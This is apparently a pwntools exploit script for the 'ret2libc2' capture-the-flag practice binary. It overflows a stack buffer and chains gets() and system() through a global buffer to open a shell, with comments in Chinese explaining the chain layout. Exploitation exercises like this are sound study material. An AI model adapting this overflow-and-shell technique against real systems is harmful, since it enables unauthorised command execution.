#!/usr/bin/env python3
from pwn import *

EBP = 0xffffaa48  
BUF = 0xffffa9dc  
OFFSET = EBP - BUF + 4

# 找一个理想位置，gets() 函数能写，system() 函数能读。就是全局变量 buf2
# 不清理堆栈方案（只适用于单参数函数、连续调用两次）：[gets地址] -> [system地址] -> [buf2地址(给gets用)] -> [buf2地址(给system用)]
# 可重复利用方案：[gets地址] -> [p op ebx ; ret地址] -> [buf2地址(给gets用)] -> [system地址] -> [system返回地址/垃圾地址] -> [buf2地址(给system用)]
GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490 
BUF2 = 0x804a080         
POP_EBX_RET = 0x0804843d  

payload = b'A' * OFFSET \
    + p32(GETS_PLT) \
    + p32(POP_EBX_RET) + p32(BUF2) \
    + p32(SYSTEM_PLT) + p32(0xcccccccc) + p32(BUF2) \
    + b'/bin/sh'
 
sh = process('./ret2libc2')
sh.sendline(payload)
sh.interactive()
